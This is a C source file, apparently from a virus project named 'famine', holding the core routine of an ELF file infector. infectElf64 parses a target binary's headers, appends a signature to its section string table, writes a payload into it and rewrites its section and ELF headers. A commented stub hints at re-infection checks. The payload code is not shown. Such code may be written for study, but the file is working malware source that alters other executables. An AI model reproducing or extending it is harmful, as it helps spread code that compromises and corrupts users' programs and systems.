
#include "includes/famine.h"
#include "includes/elf.h"
#include "includes/linked_list.h"
#include "includes/lib.h"
#include "includes/files/file.h"

#include <linux/elf.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/*
 * @name   rewriteHeader
 * @brief  This function rewrite the ELF header using the Elf64_Ehdr header struct
 *         using the t_elf64 struct
 * @param  stream the stream where to write the new header
 * @param  info the t_elf64 struct where the new header is
 * @return The number of bytes written on succes or 0 if an error happen
 */
static size_t	rewriteHeader(FILE *stream, t_elf64 **info)
{
	size_t	written;

	if (!stream || !*info)
		return (0);
	if (fseek(stream, 0, SEEK_SET) != 0)
	{
		fprintf(stderr, "Error: Failed to go at the beginning of the file\n");
		return (0);
	}
	written = fwrite(&(*info)->header, sizeof(char), sizeof(Elf64_Ehdr), stream);
	if (ferror(stream) || written != sizeof(Elf64_Ehdr))
	{
		fprintf(stderr, "Error: Failed to write the new ELF header to the file\n");
		return (0);
	}
	return (written);
}


// static bool	alreadyInfected(FILE *stream, t_elf64 **info)
// {
// 	if (!stream || !*info)
// 		return (true);
//
// 	t_ll *node = (*info)->section_header;
//
// 	while (node)
// 	{
//
// 		node = node->next;
// 	}
//
// 	return (false);
// }

static bool	init_infection(FILE *stream, t_elf64 **info)
{
	bool	error = false;

	// Reading the ELF header
	freadFromBeginning(stream, 0, sizeof((*info)->header), &(*info)->header, &error);
	if (error)
		return (false);

	// Reading the ELF section header table
	(*info)->section_header = readHeaderTable(stream, sizeof(Elf64_Shdr), (*info)->header.e_shnum, (*info)->header.e_shoff);
	if (!(*info)->section_header)
		return (false);

	// Reading the ELF program header table
	(*info)->program_header = readHeaderTable(stream, sizeof(Elf64_Phdr), (*info)->header.e_phnum, (*info)->header.e_phoff);
	if (!(*info)->program_header)
		return (false);

	return (true);
}

void	infectElf64(FILE *stream, t_file *file)
{
	t_elf64	*st = file->info;

	if (!init_infection(stream, &st))
		goto epilogue;
	else if (!appendToshstr(stream, SIGNATURE, &st))
		goto epilogue;
	else if (!writePayload(stream, &st))
		goto epilogue;
	else if (!rewriteshtab(stream, &st))
		goto epilogue;
	else if (!rewriteHeader(stream, &st))
		goto epilogue;

	epilogue:
		if (st->program_header)
			destroyList(&st->program_header);
		if (st->section_header)
			destroyList(&st->section_header);
	return;
}
